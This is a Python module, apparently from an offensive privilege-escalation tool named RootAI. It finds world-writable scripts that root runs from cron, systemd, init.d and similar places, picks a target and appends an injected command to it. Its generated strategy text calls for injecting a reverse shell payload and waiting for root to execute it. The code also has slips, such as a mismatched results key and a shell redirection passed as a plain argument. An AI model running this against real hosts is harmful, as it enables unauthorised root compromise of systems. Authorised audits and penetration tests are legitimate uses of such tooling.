"""
Root Scripts Module for RootAI
Technique #31: Writable scripts executed by root
"""

from modules.linux.base import LinuxModule
from utils.logger import Logger
from core.executor import Executor
from core.validator import Validator
from typing import Dict, Any, List
import os

class RootScripts(LinuxModule):
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        # FIXED: Pass all parameters correctly
        super().__init__(
            logger=logger,
            executor=executor,
            validator=validator,
            config=config,
            module_name=module_name,
            technique_id=technique_id,
            description="Find writable scripts executed by root"
        )
        self.results = {}
        
        self.dirs_to_scan = [
            "/etc/cron.", "/etc/init.d", "/etc/systemd/system",
            "/usr/local/bin", "/usr/local/sbin", "/opt"
        ]

    def check(self) -> bool:
        """Check for writable root scripts"""
        self.logger.info("[ROOT-SCRIPTS] 🔍 Checking for writable root scripts...")
        
        # FIXED: Use list format for commands (more reliable)
        cmd = ["find", "/etc", "/usr/local", "/opt", 
               "-type", "f", 
               "(", "-name", "*.sh", "-o", "-name", "*.py", ")",
               "-perm", "-o+w",
               "-user", "root",
               "2>/dev/null"]
        
        result = self.executor.run_command(cmd)
        
        # FIXED: Check returncode properly
        if result.get('returncode', 1) == 0 and result.get('stdout'):
            scripts = [s.strip() for s in result['stdout'].split('\n') if s.strip()]
            if scripts:
                # Limit to 30 scripts for performance
                self.results['scripts'] = scripts[:30]
                self.logger.success(f"[ROOT-SCRIPTS] Found {len(self.results['scripts'])} writable root scripts")
                
                # Log first few findings
                for script in self.results['scripts'][:5]:
                    self.logger.debug(f"[ROOT-SCRIPTS]   • {script}")
                if len(self.results['scripts']) > 5:
                    self.logger.debug(f"[ROOT-SCRIPTS]   ... and {len(self.results['scripts']) - 5} more")
                
                return True
        
        self.logger.info("[ROOT-SCRIPTS] No writable root scripts found")
        return False

    def analyze(self) -> Dict[str, Any]:
        """Analyze found writable root scripts"""
        if not self.results.get('scripts'):
            return {'exploitable': []}
        
        exploitable = []
        for script in self.results['scripts']:
            # Determine severity based on location
            if '/etc/cron' in script:
                severity = 'critical'
                reason = 'Root cron script - executed automatically'
            elif '/etc/systemd' in script:
                severity = 'critical'
                reason = 'Systemd service script - runs as service'
            elif '/etc/init.d' in script:
                severity = 'critical'
                reason = 'Init script - runs at boot/login'
            else:
                severity = 'high'
                reason = 'Root-owned executable script'
            
            # Get script permissions for context
            perm_result = self.executor.run_command(["ls", "-la", script])
            permissions = perm_result.get('stdout', 'unknown').split()[0] if perm_result.get('stdout') else 'unknown'
            
            # Check if script is in crontab
            cron_check = self._check_cron_for_script(script)
            
            exploitable.append({
                'script': script,
                'severity': severity,
                'reason': reason,
                'exploit': f"Inject payload into {script} and wait for execution",
                'permissions': permissions,
                'in_cron': cron_check,
                'confidence': 'high'
            })
            
            # Log finding
            if severity == 'critical':
                self.logger.critical(f"[ROOT-SCRIPTS] 🚨 CRITICAL: {script}")
            else:
                self.logger.warning(f"[ROOT-SCRIPTS] ⚠️  HIGH: {script}")
        
        return {
            'exploitable_findings': exploitable,
            'total_found': len(exploitable),
            'ai_context': self._generate_ai_context(exploitable)
        }
    
    def _check_cron_for_script(self, script_path: str) -> bool:
        """Check if script is referenced in cron"""
        try:
            # Check common cron locations
            cron_locations = [
                "/etc/crontab",
                "/etc/cron.d/",
                "/etc/cron.daily/",
                "/etc/cron.hourly/",
                "/etc/cron.weekly/",
                "/etc/cron.monthly/",
                "/var/spool/cron/crontabs/"
            ]
            
            for location in cron_locations:
                if os.path.isdir(location):
                    cmd = ["grep", "-r", script_path, location, "2>/dev/null"]
                else:
                    cmd = ["grep", script_path, location, "2>/dev/null"]
                
                result = self.executor.run_command(cmd)
                if result.get('returncode') == 0 and result.get('stdout'):
                    return True
        except:
            pass
        return False
    
    def _generate_ai_context(self, exploitable: List[Dict[str, Any]]) -> str:
        """Generate AI analysis context"""
        context = "WRITABLE ROOT SCRIPTS ANALYSIS:\n"
        context += f"Total writable root scripts found: {len(exploitable)}\n\n"
        
        if exploitable:
            context += "CRITICAL FINDINGS:\n"
            for exp in [e for e in exploitable if e['severity'] == 'critical']:
                context += f"- {exp['script']}\n"
                context += f"  Reason: {exp['reason']}\n"
                if exp.get('in_cron'):
                    context += f"  ⚠️  Found in cron schedule\n"
            
            context += "\nHIGH SEVERITY:\n"
            for exp in [e for e in exploitable if e['severity'] == 'high']:
                context += f"- {exp['script']} (Permissions: {exp.get('permissions', 'unknown')})\n"
        
        context += "\nEXPLOITATION STRATEGY:\n"
        context += "1. Identify script execution trigger (cron, systemd, manual)\n"
        context += "2. Inject appropriate reverse shell payload\n"
        context += "3. Wait for script execution or trigger manually\n"
        
        return context

    def recommend(self) -> Dict[str, Any]:
        """Generate exploitation recommendations based on analysis"""
        if not self.results.get('scripts'):
            return {
                'action': 'skip',
                'reason': 'No writable root scripts found',
                'safe_mode_allowed': True
            }
        
        # Re-analyze to get current findings
        analysis = self.analyze()
        exploitable = analysis.get('exploitable_findings', [])
        
        if not exploitable:
            return {
                'action': 'monitor',
                'reason': 'No exploitable root scripts',
                'safe_mode_allowed': True
            }
        
        # Find the most critical script (cron > systemd > others)
        critical_scripts = [e for e in exploitable if '/etc/cron' in e['script']]
        if critical_scripts:
            target = critical_scripts[0]
        else:
            target = exploitable[0]  # First script found
        
        return {
            'action': 'exploit' if not self.config.get('safe_mode', True) else 'manual',
            'target': target['script'],
            'technique': 'Script injection',
            'confidence': 'high',
            'safe_mode_allowed': not self.config.get('safe_mode', True),
            'details': f"Writable root script: {target['script']} ({target['reason']})"
        }

    def exploit(self) -> Dict[str, Any]:
        """Attempt to exploit identified writable root scripts if safe_mode is false"""
        if self.config.get('safe_mode', True):
            self.logger.info("[ROOT-SCRIPTS] Skipping exploitation: safe_mode enabled")
            return {'exploited': False, 'details': 'Safe mode enabled'}
        
        # Get current findings
        analysis = self.analyze()
        exploitable = analysis.get('exploitable', [])
        
        if not exploitable:
            self.logger.info("[ROOT-SCRIPTS] No exploitable root scripts")
            return {'exploited': False, 'details': 'No exploitable scripts'}
        
        self.logger.info("[ROOT-SCRIPTS] 🚀 Attempting to exploit writable root scripts...")
        exploitation_results = []
        
        # Pick the most critical script to exploit
        target_script = None
        for script_info in exploitable:
            if script_info['severity'] == 'critical':
                target_script = script_info
                break
        
        if not target_script:
            target_script = exploitable[0]  # Fallback to first script
        
        script_path = target_script['script']
        
        # FIXED: Use actual exploit payload (simplified for testing)
        # In real scenario, you'd need attacker IP/port
        self.logger.critical(f"[ROOT-SCRIPTS] 🚨 Attempting to exploit {script_path}...")
        
        # Method 1: Add simple test payload (non-destructive)
        test_payload = "echo '[ROOT-SCRIPTS] Vulnerable script executed as: '; id"
        
        # FIXED: Use list format for command
        cmd = ["sh", "-c", f"echo '{test_payload}' >> {script_path}"]
        result = self.executor.run_command(cmd)
        
        if result.get('returncode') == 0:
            self.logger.critical(f"[ROOT-SCRIPTS] 🎉 Successfully injected test payload into {script_path}")
            
            # Verify injection worked
            verify_cmd = ["tail", "-n", "2", script_path]
            verify_result = self.executor.run_command(verify_cmd)
            
            exploitation_results.append({
                'script': script_path,
                'success': True,
                'method': 'script injection',
                'verification': verify_result.get('stdout', ''),
                'details': 'Test payload injected successfully'
            })
            
            # Clean up the test payload (optional, for safety)
            cleanup_cmd = ["sed", "-i", f"$ d", script_path]  # Remove last line
            self.executor.run_command(cleanup_cmd)
            
            return {'exploited': True, 'details': exploitation_results}
        else:
            self.logger.error(f"[ROOT-SCRIPTS] ❌ Failed to inject into {script_path}")
            exploitation_results.append({
                'script': script_path,
                'success': False,
                'error': result.get('stderr', 'Unknown error')
            })
        
        return {
            'exploited': any(r.get('success', False) for r in exploitation_results),
            'details': exploitation_results
        }